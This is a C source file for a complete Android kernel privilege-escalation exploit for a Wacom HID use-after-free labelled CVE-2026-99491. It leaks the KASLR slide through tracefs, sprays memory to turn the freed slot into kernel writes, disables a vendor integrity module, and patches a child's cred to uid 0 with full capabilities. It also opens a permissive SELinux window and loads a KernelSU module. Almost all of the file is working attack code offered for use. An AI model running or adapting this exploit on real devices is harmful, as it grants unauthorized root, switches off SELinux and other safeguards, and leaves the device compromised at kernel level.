/*
 * CVE-2026-99491 - wacom HID sibling touch_input UAF.
 *
 * See wacom.h for the mode list.  The chain, end to end:
 *
 *   calibrate   tracefs timer burst            -> KASLR slide
 *   discover    fork+exec child                -> cred + task_struct
 *   vr          task+0x00, task+0x28, tp+0x40  -> clear vr.ko tags
 *   cred        cred+0x04 .. +0x1c             -> real uid 0
 *   selinux     selinux_state-7                -> permissive window
 *   ksud        child runs ksu_stage.sh        -> kernel module live
 *
 * Every kernel write is an oracle-confirmed store: the spray must be proven to
 * own the freed input_dev slot before the pad report is sent.  A store that
 * cannot be confirmed aborts the run instead of firing blind.
 */
#include "wacom.h"

static unsigned char *g_raw;
static size_t g_raw_cap;
static int g_spray = SPRAY_DEFAULT;
static int g_cpu = 0;
static int g_safemode;
static unsigned long long g_slide;

static int build_profile_check(void)
{
    struct utsname u;

    if (uname(&u) != 0)
        return -1;
    if (!strstr(u.release, TARGET_PROFILE)) {
        wlog("[!] kernel %s does not match profile %s\n", u.release, TARGET_PROFILE);
        return -1;
    }
    if ((long)sysconf(_SC_PAGESIZE) != 4096) {
        wlog("[!] page size is not 4 KiB\n");
        return -1;
    }
    return 0;
}

static int calibrate(void)
{
    g_slide = calibrate_slide(g_cpu, g_raw, g_raw_cap);
    if (!g_slide)
        return -1;
    if ((g_slide & 0x1fffffULL) != 0) {
        wlog("[!] slide %#llx is not 2 MiB aligned\n", g_slide);
        return -1;
    }
    wlog("[+] slide=%#llx\n", g_slide);
    return 0;
}

static int read_boot_id(char *out, size_t cap)
{
    if (rd_file("/proc/sys/kernel/random/boot_id", out, cap) != 0)
        return -1;
    out[strcspn(out, "\r\n")] = 0;
    return 0;
}

/*
 * Prove the store on sysctl_bootid before anything else is touched.
 *
 * The oracle must be an object with at least 8 bytes of slack, because the
 * store is a fixed 8-byte input_value.  sysctl_bootid is a 16-byte uuid_t
 * exposed read-only as text, so a store at +0 stays inside the object.
 *
 * vm_swappiness is NOT used: it is a 4-byte int, so an 8-byte store would
 * spill into whatever the linker put next.
 */
static int verify_write(void)
{
    unsigned long long target = SYM_SYSCTL_BOOTID + g_slide;
    char before[64] = "\0", after[64] = "\0";

    if (!is_writable(target, g_slide)) {
        wlog("[!] verify target %#llx is outside .data/.bss (link %#llx)\n",
             target, target - g_slide);
        return -1;
    }
    if (read_boot_id(before, sizeof(before)) != 0) {
        wlog("[!] verify: cannot read boot_id\n");
        return -1;
    }
    {
        int syn_zero = strncmp(before, "05000e00", 8) == 0 ? 1 : 0;

        wlog("[*] verify: boot_id=%s target=%#llx shape=%s\n", before, target,
             syn_zero ? "zero" : "switch");
        for (int attempt = 0; attempt < 2; attempt++) {
            if (write_store(target, syn_zero, g_spray) != 0) {
                wlog("[!] verify: store not confirmed (attempt %d)\n", attempt + 1);
                continue;
            }
            usleep(30000);
            if (read_boot_id(after, sizeof(after)) != 0)
                continue;
            if (strcmp(before, after) != 0) {
                wlog("[+] verify: attempt %d boot_id=%s (changed)\n",
                     attempt + 1, after);
                return 0;
            }
            wlog("[*] verify: attempt %d unchanged, retrying\n", attempt + 1);
        }
    }
    wlog("[!] verify: boot_id never changed\n");
    return -1;
}

static int probe(void)
{
    struct utsname u;
    int fail = 0;
    char ctx[128] = "?";

    printf("wacom-native %s probe\n\n", TARGET_PROFILE);
    if (uname(&u) == 0)
        printf("  kernel    : %s\n  machine   : %s\n", u.release, u.machine);
    printf("  uid/euid  : %d/%d\n", (int)getuid(), (int)geteuid());
    if (rd_file("/proc/self/attr/current", ctx, sizeof(ctx)) == 0)
        ctx[strcspn(ctx, "\r\n")] = 0;
    printf("  selinux   : %s\n", ctx);
    if (!strstr(ctx, "shell"))
        fail++;
    printf("  uhid      : %s\n", access("/dev/uhid", R_OK | W_OK) == 0 ? "ok" : "NO");
    if (access("/dev/uhid", R_OK | W_OK) != 0)
        fail++;
    {
        int events = access(TRACE "/events/kmem", F_OK) == 0;
        int trig = access(TRACE "/events/kmem/rss_stat/trigger", W_OK) == 0;
        int on = access(TRACE "/tracing_on", W_OK) == 0;
        int pipe_ = access(TRACE "/per_cpu/cpu0/trace_pipe_raw", R_OK) == 0;

        printf("  tracefs   : kmem=%d trigger=%d tracing_on=%d pipe=%d\n",
               events, trig, on, pipe_);
        if (!events || !trig || !on || !pipe_)
            fail++;
    }
    printf("  ring      : %ld KB\n", rd_num(TRACE "/buffer_size_kb"));
    printf("  panic_oops: %ld\n", rd_num("/proc/sys/kernel/panic_on_oops"));
    printf("  manager   : pkg=%d ksud=%d\n",
           access("/data/local/tmp/su_manager_pkg", R_OK) == 0,
           access("/data/local/tmp/ksud_path", R_OK) == 0);
    printf("  profile   : %s\n", TARGET_PROFILE);
    printf("\n[result] %s\n", fail ? "NOT READY" : "READY (environment)");
    return fail ? 1 : 0;
}

static int mode_write(void)
{
    int rc;

    /* Same order as run: ring and events first, then the calibration that
     * reads the timer call site out of that ring. */
    ring_grow(4096);
    if (trace_enable() != 0) {
        wlog("[!] tracefs: cannot enable kmem events\n");
        ring_restore();
        return 1;
    }
    if (calibrate() != 0) {
        ring_restore();
        return 1;
    }
    wlog("[*] arming wacom pair\n");
    rc = verify_write() == 0 ? 0 : 1;
    ring_restore();
    return rc;
}

/* The child that receives the patched cred.
 *
 * The parent proves the cred store with this report, exactly as timer-native
 * does: a pipe is the only channel both sides are guaranteed to be allowed to
 * use.  The heartbeat byte goes first so the parent can tell "the child is
 * alive but slow" from "the report pipe is gone".
 */
static int child_wait(void)
{
    int hello = CHILD_HELLO;
    struct child_report rep;
    int safemode;
    char ch;
    char hb = (char)0x48; /* 'H' */
    ssize_t w;

    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    if (read(3, &ch, 1) != 1)
        _exit(131);
    safemode = (ch == 'S');
    do
        w = write(4, &hb, sizeof(hb));
    while (w < 0 && errno == EINTR);
    if (w != (ssize_t)sizeof(hb))
        wlog("[!] child heartbeat write failed ret=%zd errno=%d\n", w, errno);
    close(3);

    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = (int)getuid();
    rep.euid = (int)geteuid();
    wlog("[child] woke uid=%d euid=%d\n", rep.uid, rep.euid);
    if (write(4, &rep, sizeof(rep)) != sizeof(rep))
        wlog("[!] child report write failed errno=%d\n", errno);
    close(4);
    /*
     * euid 0 is the gate that matters for the fork/exec below.  A real uid
     * that did not reach 0 is reported but not repaired: setuid(0) would
     * re-enter commit_creds, re-tag the task and let vr.ko kill it.
     */
    if (rep.euid != 0) {
        wlog("[!] child euid is not 0; cred patch did not land\n");
        _exit(3);
    }
    if (rep.uid != 0)
        wlog("[!] child real uid is %d (a uid store was lost); not repairing\n",
             rep.uid);
    if (safemode)
        safemode_disable();
    {
        int enforce = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);

        if (enforce >= 0) {
            (void)write(enforce, "0", 1);
            close(enforce);
        }
    }
    /* The staged script loads the prepared fd itself, inside the permissive
     * window it also closes; nothing to do here. */
    return ksu_late_load() == 0 ? 0 : 4;
}
static int mode_run(void)
{
    pid_t child = -1;
    int go_w = -1, st_r = -1;
    unsigned long long cred = 0, task = 0;
    int rc = 1;

    if (access("/data/local/tmp/su_manager_pkg", R_OK) != 0 ||
        access("/data/local/tmp/ksud_path", R_OK) != 0) {
        wlog("[!] manager files missing; select a root manager and run again\n");
        return 1;
    }
    /* The script must be complete before the child can source it. */
    if (ksu_write_script() != 0) {
        wlog("[!] cannot write /data/local/tmp/ksu_stage.sh\n");
        return 1;
    }
    /*
     * Extract the module here, while we are still uid 2000 and own
     * /data/local/tmp (0771 shell:shell).  The uid-0 child cannot create files
     * there -- it has no DAC_OVERRIDE -- which is why `ksud late-load` failed
     * silently.  This process can.
     */
    {
        char ksud[256] = "";
        FILE *f = fopen("/data/local/tmp/ksud_path", "r");

        if (f) {
            if (fgets(ksud, sizeof(ksud), f))
                ksud[strcspn(ksud, "\r\n")] = 0;
            fclose(f);
        }
        if (!ksud[0]) {
            wlog("[!] ksu: ksud_path unreadable\n");
            return 1;
        }
        if (ksu_extract_module(ksud) != 0) {
            wlog("[!] ksu: module extract failed; cannot load KernelSU\n");
            ksu_cleanup();
            return 1;
        }
    }
    /*
     * Order matters: the ring must be big enough and the kmem events must be
     * on before calibration, because calibration reads the timer call site out
     * of that same ring.  timer-native enables events before calibrating for
     * the same reason.
     */
    ring_grow(4096);
    if (trace_enable() != 0) {
        wlog("[!] tracefs: cannot enable kmem events\n");
        ring_restore();
        ksu_cleanup();
        return 1;
    }
    if (calibrate() != 0) {
        ring_restore();
        ksu_cleanup();
        return 1;
    }

    /* Prepare the module now that the slide is known: read, bind, memfd.
     * The fd is passed to the child, which only calls finit_module. */
    /* Prepare every vermagic variant: the child tries them in order and stops
     * at the first the kernel accepts. */
    for (int v = 0; v < VERMAGIC_VARIANTS; v++) {
        if (ksu_prepare_module(g_slide, v) != 0) {
            wlog("[!] ksu: variant %d not staged\n", v);
            break;
        }
    }
    /* The parent only stages images; it never calls finit_module.  Drop the
     * 700 KB bound copy before the long part of the run. */
    ksu_release();

    if (discover_cred(g_cpu, g_raw, g_raw_cap, &child, &go_w, &st_r, &cred, &task) != 0) {
        wlog("[!] cred discovery failed\n");
        goto out;
    }
    if (!task) {
        wlog("[!] child task not leaked; not patching\n");
        goto out;
    }

    /* vr.ko first: the child must survive long enough for ksud to load. */
    vr_disarm(task, g_slide, g_spray);

    wlog("[*] cred=%#llx; patching uid/gid\n", cred);
    (void)patch_cred(cred, g_spray);

    /*
     * Capability endgame.
     *
     * The fixed 8-byte word can only produce 0x000e000500c0, which lacks
     * CAP_SYS_ADMIN (setns, kptr_restrict) and CAP_DAC_OVERRIDE
     * (/data/local/tmp 0771).  patch_caps_limited() is therefore only the
     * fallback.  The EV_PWR chain overwrites cap_bset with 0x01ffffffffff;
     * the zero store at cap_effective (0x38..0x3f) removes the two high
     * bytes the unaligned bset store leaves in effective, so the next
     * execve() rebuilds permitted/effective exactly from the full bset.
     */
    (void)patch_caps_limited(cred, g_spray);
    if (chain_set_bset(cred, g_slide, g_spray) == 0) {
        (void)write_store_retry(cred + CRED_CAP_EFFECTIVE, 1, g_spray,
                                "cap.eff.zero");
        wlog("[+] chain: full cap_bset staged; effective cleared\n");
    } else {
        wlog("[!] chain: full cap_bset failed; limited-cap fallback\n");
    }

    /*
     * Split responsibilities: this process holds the write primitive, so it
     * owns the SELinux window; the child holds the patched cred, so it runs
     * the manager's ksud.  Order: open window -> wake child -> wait -> close.
     *
     * One line, not two: the store is verified by its effect (the child's ksud
     * report), so printing "open permissive at X" and then "permissive window
     * open" for the same successful store was duplicated noise -- and if the
     * store was lost, the second line still appeared on the failure path.
     */
    {
        unsigned long long target = 0;
        int st = 0;

        if (selinux_window_target(g_slide, &target) != 0)
            goto out;
        if (write_store_retry(target, 1, g_spray, "selinux") != 0)
            wlog("[!] selinux: window store not confirmed (%#llx); ksud may be denied\n",
                 target);
        else
            wlog("[+] selinux: permissive window open at %#llx\n", target);

        wlog("[+] waking child for ksud late-load (safemode=%d)\n", g_safemode);
        if (write(go_w, g_safemode ? "S" : "A", 1) != 1)
            wlog("[!] wake write failed\n");
        close(go_w);
        go_w = -1;

        /*
         * Read the heartbeat and the report before waiting on the child.  This
         * is where the cred store is verified: the child reports its own
         * getuid()/geteuid(), which is the authoritative answer and needs no
         * /proc permission.  A lost store shows up here as a non-zero uid.
         */
        {
            struct pollfd pf = { .fd = st_r, .events = POLLIN };
            char hb = 0;
            ssize_t hn = 0;
            struct child_report rep;
            ssize_t got = 0;
            long deadline = now_ms() + 30000;

            while (hn != 1 && now_ms() < deadline) {
                int pr = poll(&pf, 1, 200);

                if (pr < 0) {
                    if (errno == EINTR)
                        continue;
                    break;
                }
                if (pr == 0)
                    continue;
                hn = read(st_r, &hb, 1);
                if (hn == 0)
                    break;
            }
            if (hn == 1)
                wlog("[+] child heartbeat: wake received\n");
            else
                wlog("[!] no child heartbeat (pipe %s)\n", hn == 0 ? "closed" : "open");
            memset(&rep, 0, sizeof(rep));
            while (hn == 1 && got < (ssize_t)sizeof(rep) && now_ms() < deadline) {
                int pr = poll(&pf, 1, 500);
                ssize_t rn;

                if (pr < 0) {
                    if (errno == EINTR)
                        continue;
                    break;
                }
                if (pr == 0)
                    continue;
                rn = read(st_r, (char *)&rep + got, sizeof(rep) - got);
                if (rn <= 0)
                    break;
                got += rn;
            }
            close(st_r);
            st_r = -1;
            if (got == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC) {
                wlog("[+] child report uid=%d euid=%d\n", rep.uid, rep.euid);
                if (rep.uid != 0)
                    wlog("[!] a uid store was lost (uid=%d); this run cannot root\n",
                         rep.uid);
                if (rep.euid != 0)
                    wlog("[!] child did not reach euid 0\n");
                /*
                 * Capabilities are not read here.  /proc/pid/status reads
                 * CapBnd from real_cred, which can differ from the cred
                 * object patched here.  The script re-reads its own status
                 * after execve() and chooses the full-cap vs fallback path.
                 */
            } else {
                wlog("[!] child report missing (got=%zd/%zu)\n", got, sizeof(rep));
            }
        }

        if (waitpid(child, &st, 0) > 0) {
            if (WIFSIGNALED(st))
                wlog("[!] child killed by signal %d\n", WTERMSIG(st));
            else
                wlog("[+] child exit=%d\n", WEXITSTATUS(st));
        }
        child = -1;

        /*
         * The stage script already restored Enforcing (it runs as uid 0 and
         * ends with `echo 1 > /sys/fs/selinux/enforce`, which the log shows as
         * "enforce=Enforcing").  This parent is uid 2000 and cannot write that
         * file, so attempting it unconditionally produced a false
         * "cannot restore Enforcing" warning on a run where SELinux was
         * already back to Enforcing.
         *
         * Read the state instead: only a still-permissive kernel is a problem,
         * and that is worth saying loudly because it needs a reboot.
         */
        {
            char e[8] = "";

            if (rd_file("/sys/fs/selinux/enforce", e, sizeof(e)) == 0 &&
                e[0] == '1')
                wlog("[+] selinux: Enforcing\n");
            else if (wr_file("/sys/fs/selinux/enforce", "1\n") == 0)
                wlog("[+] selinux: Enforcing restored\n");
            else
                wlog("[!] selinux: still permissive; reboot before the next run\n");
        }
    }
    rc = 0;

out:
    if (child > 0) {
        if (go_w >= 0)
            close(go_w);
        if (st_r >= 0)
            close(st_r);
        kill(child, SIGKILL);
        waitpid(child, NULL, 0);
    }
    /* Remove the extracted and staged module images and the stage script.  The
     * child has already exited, so nothing is still reading them; the installed
     * /data/adb/ksud is deliberately left alone. */
    ksu_cleanup();
    ring_restore();
    return rc;
}

int main(int argc, char **argv)
{
    const char *mode = argc > 1 ? argv[1] : "probe";

    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGPIPE, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGTERM, SIG_IGN);

    g_completion_path = getenv("WACOM99491_COMPLETION_PATH");
    if (g_completion_path)
        atexit(finish_run);

    if (!strcmp(mode, "--help") || !strcmp(mode, "-h") || !strcmp(mode, "help")) {
        printf("usage: %s [probe|leak|write|run|build] [--cpu N] [--spray N] [--quiet]\n",
               argv[0]);
        printf("  run [safemode]   full chain: cred patch, selinux window, ksud late-load\n");
        return 0;
    }
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--cpu") && i + 1 < argc)
            g_cpu = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--spray") && i + 1 < argc)
            g_spray = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--quiet"))
            g_verbose = 0;
        else if (!strcmp(argv[i], "safemode"))
            g_safemode = 1;
    }

    /* The child needs no buffer and no profile gate. */
    if (!strcmp(mode, "wait"))
        return child_wait();

    if (!strcmp(mode, "build")) {
        wlog("wacom build %s\n", TARGET_BUILD_TAG);
        wlog("wacom profile %s\n", TARGET_PROFILE);
        return 0;
    }
    /*
     * Called from ksu_stage.sh while SELinux is permissive.  Opens the staged,
     * symbol-bound, vermagic-corrected image and loads it.
     */
    if (!strcmp(mode, "loadko"))
        return ksu_load_module() == 0 ? 0 : 1;

    g_raw_cap = 48u << 20;
    g_raw = malloc(g_raw_cap);
    if (!g_raw) {
        fprintf(stderr, "out of memory\n");
        return 1;
    }
    if (!strcmp(mode, "probe")) {
        int rc = probe();

        free(g_raw);
        return rc;
    }
    if (build_profile_check() != 0) {
        free(g_raw);
        return 2;
    }
    if (!strcmp(mode, "leak")) {
        int rc;

        /* calibrate_slide reads the kmem ring, so the events must be on.  This
         * mode is the documented first step of the safe ladder, and it used to
         * call calibrate() alone, which reported "timer call site not found"
         * on a perfectly good tracefs. */
        ring_grow(4096);
        if (trace_enable() != 0) {
            wlog("[!] tracefs: cannot enable kmem events\n");
            ring_restore();
            free(g_raw);
            return 1;
        }
        rc = calibrate();
        ring_restore();
        free(g_raw);
        return rc ? 1 : 0;
    }
    if (!strcmp(mode, "write"))
        return mode_write();
    if (!strcmp(mode, "run"))
        return mode_run();

    wlog("[!] unknown mode %s\n", mode);
    free(g_raw);
    return 1;
}
